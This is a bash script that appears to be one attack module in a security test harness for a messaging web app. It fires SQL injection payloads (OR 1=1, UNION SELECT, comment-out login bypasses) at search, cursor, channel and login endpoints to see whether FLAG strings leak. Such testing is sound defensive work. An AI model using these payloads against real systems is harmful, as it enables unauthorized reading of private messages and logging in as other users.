#!/usr/bin/env bash
# Attack: SQL injection.
#
# If the app builds SQL by pasting request text into the query string, a quote
# in the input changes the query. Three places take free text: the search term,
# the pagination cursor, and the login username. The payloads close the string
# and add "OR 1=1" so the WHERE clause (including its membership filter) matches
# every row, or comment out the password check at login. A parameterised query
# treats all of this as plain text and returns nothing.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
enc(){ python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }
{ for p in "' OR 1=1 --" "%' OR 1=1 --" "%') OR 1=1 --" "%' OR '1'='1" "\" OR 1=1 --" "%\" OR 1=1 --" \
           "x' UNION SELECT body FROM messages --" "FLAG%' OR body LIKE '%FLAG"; do
    api "$t" GET "/api/search?q=$(enc "$p")&limit=200"
    api "$t" GET "/api/search?q=FLAG&workspace_id=$(enc "1 OR 1=1")&limit=200"
    api "$t" GET "/api/search?q=FLAG&cursor=$(enc "$p")"
  done
  for c in 1 2 3; do api "$t" GET "/api/channels/$(enc "$c OR 1=1")/messages"; done
  # login bypass: become the first user without a password
  for u in "' OR 1=1 --" "' OR '1'='1' --" "\" OR 1=1 --" "admin' --"; do
    v=$(api "" POST /api/auth/login "$(python3 -c 'import json,sys;print(json.dumps({"username":sys.argv[1],"password":"x"*10}))' "$u")" \
        | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token") or "")
except Exception: print("")')
    [ -z "$v" ] && continue
    for c in $(channel_ids "$t"); do read_channel "$v" "$c"; done
    pages "$v" "/api/search?q=FLAG"
  done
} | flags
